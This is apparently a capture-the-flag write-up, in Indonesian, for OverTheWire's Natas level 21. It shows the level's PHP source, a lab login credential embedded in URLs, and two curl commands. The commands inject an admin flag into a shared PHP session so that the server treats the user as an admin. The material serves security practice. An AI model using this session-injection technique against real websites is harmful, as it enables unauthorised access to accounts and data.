# soal
Username: natas21
URL:      http://natas21.natas.labs.overthewire.org

# solve
login menggunakan credential http://natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH@natas21.natas.labs.overthewire.org
setelah login tterdapat juga webiste lain di url http://natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH@natas21-experimenter.natas.labs.overthewire.org

## reguler
```php
<?php
function print_credentials() { /* {{{ */
    if($_SESSION and array_key_exists("admin", $_SESSION) and $_SESSION["admin"] == 1) {
    print "You are an admin. The credentials for the next level are:<br>";
    print "<pre>Username: natas22\n";
    print "Password: <censored></pre>";
    } else {
    print "You are logged in as a regular user. Login as an admin to retrieve credentials for natas22.";
    }
}
/* }}} */
session_start();
print_credentials();
```

## experiment
```php
</p>
<?php

session_start();

// if update was submitted, store it
if(array_key_exists("submit", $_REQUEST)) {
    foreach($_REQUEST as $key => $val) {
    $_SESSION[$key] = $val;
    }
}

if(array_key_exists("debug", $_GET)) {
    print "[DEBUG] Session contents:<br>";
    print_r($_SESSION);
}

// only allow these keys
$validkeys = array("align" => "center", "fontsize" => "100%", "bgcolor" => "yellow");
$form = "";

$form .= '<form action="index.php" method="POST">';
foreach($validkeys as $key => $defval) {
    $val = $defval;
    if(array_key_exists($key, $_SESSION)) {
    $val = $_SESSION[$key];
    } else {
    $_SESSION[$key] = $val;
    }
    $form .= "$key: <input name='$key' value='$val' /><br>";
}
$form .= '<input type="submit" name="submit" value="Update" />';
$form .= '</form>';

$style = "background-color: ".$_SESSION["bgcolor"]."; text-align: ".$_SESSION["align"]."; font-size: ".$_SESSION["fontsize"].";";
$example = "<div style='$style'>Hello world!</div>";

?>
```

## exploit
```bash
curl -i -s -c /tmp/cookie.txt -d "submit&admin=1" \
http://natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH@natas21-experimenter.natas.labs.overthewire.org/?debug


curl -i -s -b /tmp/cookie.txt \
http://natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH@natas21.natas.labs.overthewire.org
```

# flag
